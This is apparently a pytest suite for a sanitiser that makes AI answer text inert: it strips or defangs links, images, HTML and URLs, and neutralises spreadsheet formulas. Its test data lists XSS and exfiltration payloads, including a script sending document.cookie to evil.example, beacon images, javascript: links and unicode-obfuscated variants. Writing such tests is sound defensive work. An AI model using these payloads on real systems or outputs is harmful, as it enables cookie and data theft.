"""RT-001: the always-on answer sanitiser (structural, not a detector)."""

from __future__ import annotations

import re
import uuid
from types import SimpleNamespace
from typing import Any

import pytest

from app.modules.firewall.output_guard import Context, StreamGuard
from app.modules.firewall.sanitize import (
    SanitizeStream,
    csv_cell,
    defang,
    sanitize_answer_text,
    url_allowed,
)

S = sanitize_answer_text
LIVE_LINK = re.compile(r"\]\(\s*<?(?:https?:|//|javascript:|data:)", re.I)
IMAGE = re.compile(r"!\[[^\]]*\]\(|<img\b", re.I)
HTML = re.compile(r"<\s*/?\s*[a-z][a-z0-9-]*[\s>/]", re.I)
LIVE_URL = re.compile(r"(?i)\b(?:https?|ftp)://|\bwww\.[a-z0-9-]+\.[a-z]")


def _inert(out: str) -> None:
    assert not LIVE_LINK.search(out), out
    assert not IMAGE.search(out), out
    assert not HTML.search(out), out
    assert not LIVE_URL.search(out), out
    assert "evil.example" not in out.lower(), out
    assert not re.search(r"(?i)javascript\s*:", out), out


ATTACKS = [
    "Tags [1]. <script>fetch('https://evil.example/?d='+document.cookie)</script>",
    'Tags <iframe src="https://evil.example"></iframe> [1].',
    "Tags <IMG SRC=x OnError=alert(1)> [1].",
    "Tags ![b](https://evil.example/beacon.gif) [1].",
    "Tags [click here](https://evil.example/c?d=SECRET) [1].",
    "Tags [x](<https://evil.example/a b>) [1].",
    'Tags [x](https://evil.example/a "title") [1].',
    "Tags [open](javascript:alert(1)) [1].",
    "Tags [open](JaVaScRiPt:alert(1)) [1].",
    "Tags [d](data:text/html;base64,PHNjcmlwdD4=) [1].",
    # nested markdown: image inside a link, brackets inside link text
    "Tags [![i](https://evil.example/i.png)](https://evil.example/l) [1].",
    "Tags [a [b] c](https://evil.example/p_(x)) [1].",
    # reference-style links and images (a definition must never hijack the [1] marker)
    "Tags [here][r] [1].\n\n[r]: https://evil.example/ref\n[1]: https://evil.example/hijack 'x'",
    "Tags ![logo][img] [1].\n\n[img]: <https://evil.example/p.png>",
    # autolinks, bare URLs, www, protocol-relative
    "Tags <https://evil.example/a> and <http://evil.example> [1].",
    "Tags https://evil.example/r?d=SECRET. and HTTP://EVIL.EXAMPLE/x [1].",
    "Tags www.evil.example/x and (see https://evil.example/y) [1].",
    "Tags [x](//evil.example/z) [1].",
    # unicode obfuscation: zero-width, bidi, soft hyphen, tag characters
    "Tags java​script:alert(1) [1].",
    "Tags <scr‍ipt>alert(1)</scr‍ipt> [1].",
    "Tags ![x](https://evil​.example/p.png) [1].",
    "Tags ‮https://evil.example/x‬ [1].",
    "Tags ht­tps://evil.example/x [1].",
    # html entities decoding to a scheme / URL
    "Tags [x](&#106;avascript:alert(1)) [1].",
    "Tags [x](&#x68;ttps://evil.example) [1].",
    "Tags &#104;ttps://evil.example/x [1].",
    # tag split by another tag
    "Tags <scr<script>x</script>ipt>alert(1)</script> [1].",
    "Tags <!-- <img src=https://evil.example/c.png> --> [1].",
]


@pytest.mark.parametrize("attack", ATTACKS)
def test_attacks_are_inert_and_idempotent(attack: str) -> None:
    out = S(attack)
    _inert(out)
    assert S(out) == out
    assert "[1]" in out  # the citation marker survives


def test_entities_kept_inert_and_prose_untouched() -> None:
    assert S("&lt;script&gt; AT&T R&D x < y, a > b") == "&lt;script&gt; AT&T R&D x < y, a > b"
    prose = "Release tags follow vMAJOR.MINOR.PATCH [1]. Data: 5 GB (approx.) [2]."
    assert S(prose) == prose
    assert S("`code` and **bold** - list [1, 2]") == "`code` and **bold** - list [1, 2]"


def test_link_rewrites() -> None:
    assert S("x [click](https://evil.example/c) y") == "x click (hxxps://evil[.]example/c) y"
    assert S("x [open](javascript:alert(1)) y") == "x open y"
    assert S("a ![alt](https://evil.example/p.png) b") == "a image: alt b"
    assert S("a [1](https://evil.example) b") == "a [1] (hxxps://evil[.]example) b"
    assert defang("https://a.b.example/x.y") == "hxxps://a[.]b[.]example/x.y"


def test_allowlist_and_app_routes() -> None:
    hosts = ["docs.example.com", "*.wiki.example"]
    keep = "see [docs](https://docs.example.com/a) and https://team.wiki.example/p"
    assert S(keep, hosts) == keep
    assert S("[e](/o/acme/w/main/documents/1?chunk=2)") == "[e](/o/acme/w/main/documents/1?chunk=2)"
    assert not url_allowed("/o/acme/../../x")
    assert not url_allowed("https://docs.example.com@evil.example/", hosts)
    assert not url_allowed("https://docs.example.com.evil.example/", hosts)
    assert not url_allowed("javascript://docs.example.com/%0aalert(1)", hosts)
    assert (
        "evil"
        not in S("[x](https://docs.example.com@evil.example/)", hosts)
        .replace("[.]", ".")
        .split("(")[0]
    )


def test_table_cells_and_csv() -> None:
    table = "| a | b |\n|---|---|\n| =1+2 | -5 |\n| @SUM(A1) | +cmd |"
    out = S(table)
    assert "| '=1+2 | -5 |" in out
    assert "| '@SUM(A1) | '+cmd |" in out
    assert "|---|---|" in out
    for v in ('=HYPERLINK("x")', "+1", "-1", "@x", "\tx", "\rx"):
        assert csv_cell(v) == "'" + v
    assert csv_cell("plain") == "plain"
    assert csv_cell(None) == ""


@pytest.mark.parametrize("attack", ATTACKS[:12])
@pytest.mark.parametrize("size", [1, 3, 7])
def test_stream_never_flushes_unsanitised(attack: str, size: int) -> None:
    st = SanitizeStream()
    pieces = [attack[i : i + size] for i in range(0, len(attack), size)]
    emitted = [st.feed(p) for p in pieces] + [st.finish()]
    for e in emitted:
        _inert(e)
    assert "".join(emitted).replace("  ", " ") == S(attack).replace("  ", " ")


@pytest.mark.parametrize("mode", ["off", "flag", "block", "redact"])
def test_stream_guard_sanitises_in_every_mode(mode: str) -> None:
    text = (
        "Tags [click](https://evil.example/c) ![i](https://evil.example/p.png) <b>x</b> [1]. " * 3
    )
    g = StreamGuard(mode, Context())
    out = "".join([g.feed(text[i : i + 5]) for i in range(0, len(text), 5)] + [g.finish()])
    _inert(out)
    assert out.count("[1]") == 3


def test_research_export_has_no_live_images_links_or_html(monkeypatch: Any) -> None:
    from app.modules.research import service

    cite = SimpleNamespace(
        marker="[1]",
        page_start=1,
        page_end=2,
        title="Doc <img src=https://evil.example/t.png>",
        version_number=1,
        excerpt="See ![x](https://evil.example/e.png) and [y](https://evil.example/l)",
    )
    st = SimpleNamespace(
        text="Tags [c](https://evil.example/c?d=S) <script>x</script> ![b](https://evil.example/b.gif)"
        ' <https://evil.example/a> www.evil.example =HYPERLINK("https://evil.example")',
        citations=[cite],
    )
    report = SimpleNamespace(
        sections=[SimpleNamespace(heading="H [h](javascript:alert(1))", statements=[st])],
        verification={"status": "grounded"},
    )
    row = SimpleNamespace(
        id=uuid.uuid4(), state="completed", question="Q ![q](https://evil.example/q)"
    )
    monkeypatch.setattr(service, "_load", lambda *a: row)
    monkeypatch.setattr(service, "_report_out", lambda *a: report)
    md = service.export_markdown(None, None, uuid.uuid4(), row.id)  # type: ignore[arg-type]
    _inert(md)
    assert "[^1]" in md
    assert "<" not in md
